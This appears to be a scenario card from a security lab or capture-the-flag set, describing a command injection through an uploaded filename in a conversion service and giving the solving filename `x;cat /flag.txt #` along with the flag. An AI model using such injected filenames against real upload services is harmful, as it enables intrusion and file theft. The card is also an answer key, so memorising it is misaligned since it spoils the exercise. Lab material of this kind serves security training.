# Scenario 069 — Command injection via filename in conversion service

**Port:** 8069 · **Difficulty:** medium · **Mode:** black-box · **Vuln:** CMDI-FILE

Upload with filename `x;cat /flag.txt #` — output contains the flag.

## Flag
`FLAG{075ce44994c73924d434e5ed7491daed}`
